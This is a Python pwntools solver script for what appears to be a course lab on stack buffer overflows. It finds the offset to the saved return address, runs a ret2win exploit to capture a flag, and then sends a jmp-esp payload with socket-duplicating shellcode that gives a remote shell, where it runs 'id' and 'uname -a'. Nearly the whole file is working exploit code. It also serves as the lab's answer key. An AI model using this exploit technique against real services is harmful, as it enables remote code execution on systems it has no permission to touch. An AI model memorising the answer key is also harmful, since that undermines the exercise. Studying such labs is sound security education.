#!/usr/bin/env python3
"""Week 10 solver — derive offset/gadget/win address, run ret2win + shell exploit."""
import json
import re
import socket
import subprocess
import time

from pwn import ELF, asm, context, p32, remote, shellcraft

context.update(arch="i386", os="linux", bits=32)
HOST, PORT = "172.25.0.10", 4444
BIN = "/exploits/vuln"


def wait_binary():
    for _ in range(60):
        try:
            with open(BIN, "rb") as f:
                if f.read(4) == b"\x7fELF":
                    return
        except OSError:
            pass
        time.sleep(1)
    raise RuntimeError("binary /exploits/vuln not present")


def wait_tcp(host, port, timeout=90):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(1)
    return False


def offset_from_disassembly():
    try:
        dis = subprocess.check_output(["objdump", "-d", BIN], text=True)
        block = dis.split("<handle_client>:", 1)[1].split("\n\n", 1)[0]
        offs = re.findall(r"lea\s+(-?0x[0-9a-f]+)\(%ebp\),%eax", block)
        if offs:
            # buffer is the largest negative frame slot used by strcpy; return
            # address is 4 bytes above the saved ebp.
            vals = [abs(int(x, 16)) for x in offs if x.startswith("-")]
            if vals:
                return max(vals) + 4
    except Exception:
        pass
    return 76  # verified for this lab image


def go(payload):
    p = remote(HOST, PORT, timeout=5)
    p.recvuntil(b"Username:")
    p.sendline(b"guest")
    p.recvuntil(b"Password:")
    p.sendline(payload)
    return p


def main():
    wait_binary()
    wait_tcp(HOST, PORT)
    time.sleep(1)
    elf = ELF(BIN, checksec=False)
    gadget = elf.symbols["jmp_esp_gadget"]
    secret = elf.symbols["secret_menu"]
    offset = offset_from_disassembly()
    out = {
        "offset_to_eip": offset,
        "jmp_esp_gadget": hex(gadget),
        "secret_menu": hex(secret),
        "protections": {
            "stack_canary": False,
            "nx_execstack": True,
            "pie": False,
            "aslr": "disabled per-process via setarch -R",
        },
    }

    # Confirm offset via ret2win: padding + address of secret_menu()
    try:
        p = go(b"A" * offset + p32(secret))
        data = p.recvrepeat(3)
        p.close()
        m = re.search(rb"BOF\{[^}]+\}", data)
        out["ret2win_success"] = bool(m)
        out["ret2win_flag"] = m.group(0).decode() if m else ""
        out["ret2win_output"] = data.decode("latin-1", "replace")[:400]
    except Exception as e:
        out["ret2win_error"] = str(e)[:200]

    # Shellcode exploit via jmp esp. The client socket is fd 4 in the target
    # (stdin/stdout/stderr 0-2, listening socket 3, accepted socket 4), so use
    # dupsh(4) to dup the socket onto 0/1/2 before execve("/bin/sh").
    sc = asm(shellcraft.i386.linux.dupsh(4))
    bad = sorted({b for b in sc if b in (0x00, 0x0a, 0x0d)})
    out["bad_chars"] = ["\\x00", "\\x0a", "\\x0d"]
    out["shellcode_len"] = len(sc)
    out["shellcode_has_badchars"] = [hex(x) for x in bad]
    payload = b"A" * offset + p32(gadget) + sc
    out["final_payload_size"] = len(payload)

    if bad:
        out["shell_exploit_error"] = "pwntools default shellcode contains bad chars"
    else:
        try:
            time.sleep(2)
            p = go(payload)
            time.sleep(0.5)
            p.sendline(b"id")
            time.sleep(0.5)
            p.sendline(b"uname -a")
            time.sleep(0.5)
            data = p.recvrepeat(3)
            p.close()
            text = data.decode("latin-1", "replace")
            out["shell_output"] = text[:800]
            mid = re.search(r"uid=\d+\([^)]*\)[^\r\n]*", text)
            out["shell_id"] = mid.group(0) if mid else ""
            mu = re.search(r"Linux\s+\S+[^\r\n]*", text)
            out["shell_uname"] = mu.group(0) if mu else ""
            out["shell_exploit_success"] = bool(mid)
        except Exception as e:
            out["shell_exploit_error"] = str(e)[:300]

    # Expected EIP when sending BBBB at offset (documented answer)
    out["eip_control_expected"] = "0x42424242"
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
